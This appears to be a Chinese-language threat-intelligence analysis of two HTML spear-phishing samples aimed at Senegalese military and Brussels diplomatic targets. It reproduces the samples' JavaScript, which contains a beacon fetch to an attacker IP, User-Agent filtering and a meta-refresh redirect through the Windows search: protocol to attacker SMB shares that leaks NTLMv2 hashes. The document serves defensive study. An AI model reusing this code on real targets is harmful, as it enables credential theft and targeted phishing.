# [APT] 外交与军政主题HTML滥用search协议重定向远程SMB共享窃密与诱点执行链

* **攻击类型**：国家级 APT 跨洲同源 HTML 鱼叉攻击与 Windows `search:` URI 协议滥用（`User-Agent` 终端环境过滤 + 动态 DOM `<meta http-equiv="refresh">` 注入 + 远程公网 SMB 共享诱导访问与 NTLMv2 认证凭据泄露）
* **活跃时间与地区**：2026 年 10 月至 11 月观测到连续投递（塞内加尔军政样本捕获于 `2026-10-04`，布鲁塞尔外交智库样本捕获于 `2026-11-05`） · 横跨非洲军政武官机构（塞内加尔武装部队及军备武官）与欧洲外交智库（布鲁塞尔欧洲国际关系研究所闭门专家会议相关目标） · 实测捕获 2 份同源模板定向样本，具体中招人数未在归档中披露
* **涉事软件与样本**：
  * **恶意家族**：`APT-SearchURISMB`
  * **HTML 鱼叉附件样本**：
    * 塞内加尔军政样本：`Contact Information Regarding Cooperation Armaments and Military Attache Matters.html`（`35,214` 字节，SHA-256 `0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278`）
    * 布鲁塞尔外交样本：`Meeting_Program_Iran_Brussels_14.11.2026.html`（`5,575` 字节，SHA-256 `ec6ee066bbefbedfad45706f26e5f121e56ae696a0af6d25cc3f94ae7f48c07c`）
  * **追踪信标与远程公网 SMB 基础设施**：
    * 塞内加尔案追踪信标：`http://152[.]239[.]119[.]35/thyrs/jgalqwgipoqbg.php?id=3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d`
    * 塞内加尔案 SMB 重定向目标：`search:query=sharedDocument&crumb=location:\\152[.]239[.]119[.]35\time\3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d&displayname=sharedDocument`
    * 布鲁塞尔案 SMB 重定向目标：`search:query=&crumb=location:\\38[.]244[.]132[.]48\iran_scenarios\i.raczynski_2\&displayname=Iran%20Crisis`
  * **本地样本总库路径**：
    * `0336851d`：SHA-256 `0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278` | `样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/APT-SearchURISMB_0336851d9294_0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/APT-SearchURISMB_0336851d92948169.html`（另存解包实体：`诱骗类调研wiki/corpus/samples/unpacked/0336851d92948169/0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html`）
    * `ec6ee066`：SHA-256 `ec6ee066bbefbedfad45706f26e5f121e56ae696a0af6d25cc3f94ae7f48c07c` | `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT-SearchURISMB_ec6ee066bbef_ec6ee066bbefbedfad45706f26e5f121e56ae696a0af6d25cc3f94ae7f48c07c.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT-SearchURISMB_ec6ee066bbefbedf.html`（另存解包实体：`诱骗类调研wiki/corpus/samples/unpacked/ec6ee066bbefbedf/ec6ee066bbefbedfad45706f26e5f121e56ae696a0af6d25cc3f94ae7f48c07c.html`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：高度定制化外交议程与军政武官事务 HTML 鱼叉投递

* **行为序列与强迫交互**：
  1. **案例 1（2026-10-04 塞内加尔军政武官案）**：攻击者投递名为 `Contact Information Regarding Cooperation Armaments and Military Attache Matters.html` 的鱼叉 HTML 附件，外层套用高仿 Nextcloud 蓝白共享卡片，内部隐匿包含塞内加尔武装部队总参谋部（`Etat major général des Armées, Camp Dial Diop`）、国家宪兵、通信、卫勤、基础设施与防务安全部门（DIRPA、DIRGEN、DPSA 等）16 条真实机构地址、电话及邮箱的通信录表格作为回退诱饵。
  2. **案例 2（2026-11-05 布鲁塞尔伊朗核危机外交会议案）**：仅一个月后，攻击者向特定目标投递冒充布鲁塞尔欧洲国际关系研究所（`European Institute of International Relations, 27 A Boulevard Charlemagne, Brussels`）闭门会议议程的 `Meeting_Program_Iran_Brussels_14.11.2026.html`，并在后续重定向 UNC 路径中直接嵌入个性化目标账号标识 `i.raczynski_2`。
* **真实诱骗原话 / 界面文案**：

> **【塞内加尔军政案 HTML 标题与回退机构通信录诱饵文案（`0336851d` 实测提取）】**
> * 页面标题：`"Contact Information Regarding Cooperation, Armaments and Military Attache Matters"`（关于合作、军备与武官事务的联系信息）
> * 通信录首行机构举例：`"Etat major général des Armées"` / `"Camp Dial Diop Avenue des Jambaars - BP 4042 – Dakar"`（武装部队总参谋部 / 达喀尔贾勒·迪奥普营区）
>
> **【布鲁塞尔外交智库闭门会议议程页文案（`ec6ee066` 实测提取）】**
> * 会议标题与地点：`"Closed Expert Meeting Program / Iran Nuclear Crisis: Development Scenarios Through the End of 2027"` / `"Date: November 14, 2026 | Time: 10:00 – 18:00 Brussels Time"` / `"Venue: European Institute of International Relations, 27 A Boulevard Charlemagne, Brussels"`（闭门专家会议议程 / 伊朗核危机：截至 2027 年底的演变情景 / 地点：布鲁塞尔查理曼大道 27A 欧洲国际关系研究所）
> * 保密规程与核验诱导：`"All sessions after 12:30 are held under Chatham House Rules — no speaker names or affiliations may be cited publicly without explicit written permission."` / `"For urgent inquiries on the day of the event, contact the on-site secretariat at +32 2 280 12 68."`（12:30 后所有议程遵循查塔姆宫规则；活动当日紧急事宜请联系现场秘书处 +32 2 280 12 68。）

#### 阶段 2：逐目标信标回传与 `User-Agent` 环境过滤强迫切窗

* **行为序列与强迫交互**：
  1. 在塞内加尔军政案中，HTML 打开后立即通过 `fetch()` 向 `152[.]239[.]119[.]35/thyrs/jgalqwgipoqbg.php?id=3dc2181c...` 回传携带 64 位唯一目标 ID 的上线信标，精准确认特定收件人已点开附件。
  2. 两份样本均内置一致的 `navigator.userAgent` 检测逻辑，正则或子串过滤 **Mobile / Android / iPhone / iPad / macOS / Firefox** 访问环境：
     * 塞内加尔案若检出非目标环境，立即弹出高仿 Nextcloud 提示框 `#alertBox`，直接打印受害者当前 `User-Agent` 并明确要求必须切换至 **Chrome** 或 **Microsoft Edge** 打开以触发 Windows `search:` 协议；
     * 布鲁塞尔案若检出受阻环境，则在控制台输出 `'1'` 并停留在静态会议议程界面隐藏恶意分支，规避跨平台安全分析沙箱捕获重定向动作。
* **真实诱骗原话 / 界面文案**：

> **【塞内加尔军政案环境检测弹窗原话（`0336851d` `#alertBox` 实测提取）】**
> * `"Shared document"`（共享文档）
> * `"You are about to use a browser."`（您即将使用浏览器。）
> * `"User-Agent: <浏览器实时 UA>"`
> * `"Access is only available from a web browser Chrome or Microsoft Edge"`（仅允许通过 Chrome 或 Microsoft Edge 网页浏览器访问）
> * `"Nextcloud - a safe home for all your data"`（Nextcloud —— 您所有数据的安全家园）

#### 阶段 3：动态注入 `<meta refresh>` 调用 `search:` 协议强拉公网 SMB 共享

* **行为序列与强迫交互**：
  1. 一旦确认目标运行于允许的 Windows Chrome 或 Microsoft Edge 环境，脚本即隐藏提示/议程区块（布鲁塞尔案在 `DOMContentLoaded` 阶段将 `#block222` 设为 `display: none`），并动态创建 `<meta http-equiv="refresh">` 插入 `<head>`。
  2. `<meta refresh>` 的跳转目标强制指向 Windows 原生 `search:` URI 协议，将 `crumb=location` 参数设为攻击者控制的公网 SMB UNC 路径（`\\152[.]239[.]119[.]35\time\<id>` 或 `\\38[.]244[.]132[.]48\iran_scenarios\i.raczynski_2\`），同时以 `displayname` 伪造友好展示标题 `sharedDocument` 或 `Iran Crisis`。
  3. 为降低受害者因跳转等待产生的怀疑，塞内加尔案在注入重定向后设置 `setTimeout(..., 20000)`，延迟 20 秒显示隐藏的军政机构通信录表格 `#message` 作为业务掩护。
* **真实诱骗原话 / 界面文案**：

> **【Windows 资源管理器伪装目录标题（`displayname` 参数实测提取）】**
> * 塞内加尔军政案：`displayname=sharedDocument`（共享文档）
> * 布鲁塞尔外交案：`displayname=Iran%20Crisis`（伊朗危机）

#### 阶段 4：静默 NTLMv2 认证泄露与原生资源管理器诱点执行

* **行为序列与强迫交互**：
  1. Windows 浏览器响应 `search:` 协议并拉起本地 Windows Explorer 访问攻击者公网 SMB 共享目录时，操作系统默认自动向 `152[.]239[.]119[.]35` 或 `38[.]244[.]132[.]48` 发起 SMB 认证握手，导致当前登录用户的 Net-NTLMv2 凭据哈希面临静默泄露与离线破解/中继风险。
  2. 同时，系统原生资源管理器窗口以 `"sharedDocument"` 或 `"Iran Crisis"` 为标题向受害者展示远程 SMB 目录内容，借用系统原生文件管理器窗口信任诱导目标双击其中伪装为文档/PDF 的远程快捷方式或二阶段可执行载荷。
* **真实诱骗原话 / 界面文案**：原文未披露远程 SMB 目录内二阶段文件的具体名称或提示文案。

---

### 真实样本静态逆向与代码对抗特征

* **塞内加尔军政案（`0336851d`）信标追踪、环境筛选、`<meta refresh>` 注入与 20 秒延迟掩护源码**：
  ```javascript
  fetch('http://152.239.119.35/thyrs/jgalqwgipoqbg.php?id=3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d');
  const ua = navigator.userAgent;

  const isMobile = /Mobi|Android|iPhone|iPad|iPod/i.test(ua);
  const isMac = /Macintosh|Mac OS X/i.test(ua);
  const isFirefox = /Firefox/i.test(ua);

  const alertBox = document.getElementById('alertBox');
  const message = document.getElementById('message');

  if (isMobile || isMac || isFirefox) {
    alertBox.style.display = 'block';
    message.style.display = 'none';
  } else {
    const meta = document.createElement("meta");
    meta.httpEquiv = "refresh";
    meta.content = "0; url=search:query=sharedDocument&crumb=location:\\\\152.239.119.35\\time\\3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d&displayname=sharedDocument";
    document.head.appendChild(meta);
    alertBox.style.display = 'none';
    setTimeout(() => {
      message.style.display = 'block';
    }, 20000);
  }
  ```
* **布鲁塞尔外交案（`ec6ee066`）同源 `checkBrowser()` 过滤与 DOM 隐藏重放源码**：
  ```javascript
  (function checkBrowser() {
    const userAgent = navigator.userAgent;
    const isBlocked =
      userAgent.includes("Mobile") ||
      userAgent.includes("Mac OS") ||
      userAgent.includes("Firefox");

    window.addEventListener("DOMContentLoaded", function () {
      if (isBlocked) {
        console.log('1');
      } else {
        const div = document.getElementById("block222");
        div.style.display = "none";
        const meta = document.createElement("meta");
        meta.httpEquiv = "refresh";
        meta.content = "0; url=search:query=&crumb=location:\\\\38.244.132.48\\iran_scenarios\\i.raczynski_2\\&displayname=Iran%20Crisis";
        document.head.appendChild(meta);
      }
    });
  })();
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立新增网页全文（本档案依据原旧档案及两份本地 MalwareBazaar 归档 HTML 实样完整源码分析整理）
* **真实下载样本**：
  * `Contact Information Regarding Cooperation Armaments and Military Attache Matters.html` | SHA-256：`0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278` | 来源：`MalwareBazaar` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/APT-SearchURISMB_0336851d9294_0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/APT-SearchURISMB_0336851d92948169.html`（另存解包实体：`诱骗类调研wiki/corpus/samples/unpacked/0336851d92948169/0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html`）
  * `Meeting_Program_Iran_Brussels_14.11.2026.html` | SHA-256：`ec6ee066bbefbedfad45706f26e5f121e56ae696a0af6d25cc3f94ae7f48c07c` | 来源：`MalwareBazaar` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT-SearchURISMB_ec6ee066bbef_ec6ee066bbefbedfad45706f26e5f121e56ae696a0af6d25cc3f94ae7f48c07c.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT-SearchURISMB_ec6ee066bbefbedf.html`（另存解包实体：`诱骗类调研wiki/corpus/samples/unpacked/ec6ee066bbefbedf/ec6ee066bbefbedfad45706f26e5f121e56ae696a0af6d25cc3f94ae7f48c07c.html`）
